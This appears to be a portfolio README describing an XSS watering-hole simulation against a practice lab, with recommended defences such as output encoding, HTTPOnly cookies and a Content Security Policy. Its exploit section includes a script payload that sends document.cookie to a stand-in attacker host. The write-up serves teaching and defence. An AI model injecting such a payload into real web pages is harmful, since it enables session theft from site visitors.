# Web Application Security 🌐

**Web application vulnerability analysis, attack simulations, and security remediation documentation.**

---

## Overview

This repository contains web application security exercises including attack simulations, vulnerability assessments, and documented remediation strategies. Projects focus on understanding how attackers exploit web platforms and how to defend against them.

---

## Projects

### 1. XSS Watering Hole Attack Simulation

Simulated a cross-site scripting (XSS) attack using a watering hole technique to demonstrate how attackers inject malicious scripts into vulnerable web pages.

**Attack Scenario:**
An attacker identifies a vulnerable input field on a frequently visited internal page and injects a malicious JavaScript payload to manipulate user sessions and redirect users to attacker-controlled content.

**Exploit Technique:**
```javascript
// Malicious payload injected into vulnerable input field
javascript:alert("Session hijacking demonstration")

// More advanced payload — cookie theft
<script>
  document.location = 'https://attacker.com/steal?cookie=' + document.cookie;
</script>
```

**Impact Demonstrated:**
- Session token theft via document.cookie access
- User redirection to malicious content
- Persistent script injection affecting all site visitors
- DOM manipulation to alter page content

**Security Controls Recommended:**

| Control | Implementation |
|---------|----------------|
| Input Validation | Sanitize all user-supplied input server-side |
| Output Encoding | Encode special characters before rendering to DOM |
| Content Security Policy | `Content-Security-Policy: default-src 'self'` |
| HTTPOnly Cookies | Prevent JavaScript access to session cookies |
| X-XSS-Protection | Enable browser-level XSS filtering |

**Content Security Policy Example:**
```
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none';
```

---

## Tools Used

```
Burp Suite        Web application intercepting proxy
OWASP Juice Shop  Intentionally vulnerable web application lab
Browser DevTools  DOM inspection and script analysis
```

---

## OWASP Top 10 Coverage

| Vulnerability | Covered |
|---|---|
| A03 — Injection (XSS) | ✅ |
| A01 — Broken Access Control | Planned |
| A02 — Cryptographic Failures | Planned |
| A07 — Identification & Auth Failures | Planned |

---

## Skills Demonstrated

- Web application attack simulation
- XSS payload development and analysis
- Security control design and documentation
- OWASP framework application
- Remediation planning

---

## Author

**Iriham Nangobi Mukoka**
Cybersecurity Analyst | MBA Candidate — UNC Greensboro

[![LinkedIn](https://img.shields.io/badge/LinkedIn-0A66C2?style=flat&logo=linkedin&logoColor=white)](https://linkedin.com/in/nangobi-iriham-mukoka)
[![Portfolio](https://img.shields.io/badge/Portfolio-00d4aa?style=flat&logo=github&logoColor=white)](https://nangobiiriham.github.io)
